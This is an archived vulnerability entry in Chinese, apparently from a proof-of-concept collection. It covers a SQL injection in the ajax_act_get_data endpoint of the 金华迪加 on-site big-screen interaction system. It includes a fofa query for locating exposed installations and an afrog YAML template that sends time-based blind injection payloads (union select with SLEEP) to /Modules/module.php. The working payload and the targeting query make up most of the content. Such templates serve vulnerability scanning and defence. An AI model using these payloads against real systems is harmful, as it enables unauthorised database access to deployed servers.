---
title: 'jinhuadijia-daping-ajax-act-get-data-sqli: 金华迪加现场大屏互动系统ajax_act_get_data存在SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 金华迪加现场大屏互动系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhuadijia-daping-ajax-act-get-data-sqli.yaml
biupoc_url: https://poc.biu.life/ti/o2upRF0iTSHucuFEOsXNpRqvT3w1wAOmNTftYocH91-aGVtGInyWkUsfhtYyDYAcQy5GwoCBPqTL_dNHZ--vmK5Bl2KbcUCyO45VdsmsSU8Og6C_JFOOc6DEIYPtDiUsaFM-m0JF3iWVDFIFdYtJ0qO6IjYPC-cGe0JSFXS1SbTdVYO-3y2IXZMuvw
references:
- https://ddpoc.com/DVB-2025-9783.html
- https://bdziyi.com/58465/
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.ddpoc.com/DVB-2025-9019.html
- https://cn-sec.com/archives/3933087.html
- https://ddpoc.com/DVB-2025-9045.html
- https://www.xtcaq.com/nd.jsp?id=9467
---

# jinhuadijia-daping-ajax-act-get-data-sqli: 金华迪加现场大屏互动系统ajax_act_get_data存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/o2upRF0iTSHucuFEOsXNpRqvT3w1wAOmNTftYocH91-aGVtGInyWkUsfhtYyDYAcQy5GwoCBPqTL_dNHZ--vmK5Bl2KbcUCyO45VdsmsSU8Og6C_JFOOc6DEIYPtDiUsaFM-m0JF3iWVDFIFdYtJ0qO6IjYPC-cGe0JSFXS1SbTdVYO-3y2IXZMuvw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金华迪加现场大屏互动系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金华迪加现场大屏互动系统ajax_act_get_data存在SQL注入fofa: body="/wall/themes/meepo/assets/images/defaultbg.jpg" || title="现场活动大屏幕系统"

## PoC

```yaml
id: jinhuadijia-daping-ajax-act-get-data-sqli

info:
  name: 金华迪加现场大屏互动系统ajax_act_get_data存在SQL注入漏洞
  author: AVIC123
  severity: high
  verified: true
  description: |-
    金华迪加现场大屏互动系统ajax_act_get_data存在SQL注入
    fofa: body="/wall/themes/meepo/assets/images/defaultbg.jpg" || title="现场活动大屏幕系统"
  reference:
    - https://vip.bdziyi.com/58465/
  tags: jinhuadijia,daping,sqli
  created: 2025/08/20

set:
  hostname: request.url.host

rules:
  r0:
    request:
      method: GET
      path: /Modules/module.php?m=importlottery&c=admin&a=ajax_act_get_data&txt=%") union select 1,2,3,md5(1),5 AND (SELECT 4595 FROM (SELECT(SLEEP(5)))ZZjy)#
    expression: response.status == 200 && response.latency <= 7000 &&  response.latency >= 5000
  r1:
    request:
      method: GET
      path: /Modules/module.php?m=importlottery&c=admin&a=ajax_act_get_data&txt=%") union select 1,2,3,md5(1),5 AND (SELECT 4595 FROM (SELECT(SLEEP(10)))ZZjy)#
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_jinhuadijia-daping-ajax-act-get-data-sqli-金华迪加现场大屏互动系统ajax-act-get-data存在sql注入漏洞.yaml`](../../pocs/2025/2025_jinhuadijia-daping-ajax-act-get-data-sqli-金华迪加现场大屏互动系统ajax-act-get-data存在sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinhuadijia-daping-ajax-act-get-data-sqli.yaml
- https://ddpoc.com/DVB-2025-9783.html
- https://bdziyi.com/58465/
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://www.ddpoc.com/DVB-2025-9019.html
- https://cn-sec.com/archives/3933087.html
- https://ddpoc.com/DVB-2025-9045.html
- https://www.xtcaq.com/nd.jsp?id=9467
